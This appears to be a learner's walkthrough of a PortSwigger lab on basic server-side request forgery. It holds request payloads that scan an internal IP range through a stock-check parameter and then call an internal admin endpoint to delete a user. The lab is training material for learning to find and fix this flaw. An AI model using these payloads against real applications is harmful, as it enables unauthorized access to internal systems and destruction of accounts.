# Basic SSRF against another back-end system

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 30 November 2026  
**Status:** Solved

---

## Lab Description

This lab has a stock check feature that fetches data from an internal system.  
The application is vulnerable to Server-Side Request Forgery (SSRF).

The goal is to delete the user `carlos` by making the application send a request to the internal admin interface.

---

## Tools Used

- Burp Suite Community Edition (Proxy, Repeater, Intruder)
- Firefox with FoxyProxy

---

## Solution Steps

### 1. Find the vulnerable parameter

1. Open any product page and click **Check stock**.
2. Intercept the request in Burp. You will see a parameter similar to:

```http
POST /product/stock HTTP/2
...
stockApi=http://...
```

### 2. Discover the internal admin interface

The internal system lives on the `192.168.0.X` range.  
Use **Intruder** to brute-force the last octet:

```
stockApi=http://192.168.0.§1§:8080/admin
```

Payload type: Numbers (1–255).  
Look for a response with status **200** and content length different from the others.  
In this lab the admin interface was found at:

```
http://192.168.0.96:8080/admin
```

### 3. Access the admin page

Send the following request in Repeater:

```http
POST /product/stock HTTP/2
...
stockApi=http://192.168.0.96:8080/admin
```

The response contains the admin panel with a list of users and “Delete” links.

### 4. Delete the user carlos

Change the `stockApi` value to the delete endpoint:

```http
stockApi=http://192.168.0.96:8080/admin/delete?username=carlos
```

Send the request. The lab is solved.

---

## Why the Payload Works

The application takes the value of `stockApi` and makes a server-side HTTP request to that URL.  
Because there is no proper validation/whitelist, an attacker can point the request to any internal host, including the admin interface that is not directly accessible from the outside.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### Deleting carlos via SSRF

![Repeater - delete carlos](02-repeater-delete-carlos.png)

### Admin page retrieved via SSRF

![Repeater - admin page](03-repeater-admin-page.png)

### Finding the internal IP with Intruder

![Intruder results](04-intruder-find-ip.png)

---

## Key Takeaways

- Classic basic SSRF: attacker controls the URL that the server requests.
- Internal admin interfaces are a common high-value target.
- When the internal IP is unknown, Intruder (or a simple script) can be used to scan common private ranges.
- Always check whether the application fetches any external/internal resources based on user input.

---

## References

- [PortSwigger – Server-side request forgery (SSRF)](https://portswigger.net/web-security/ssrf)
- [Lab link](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system)
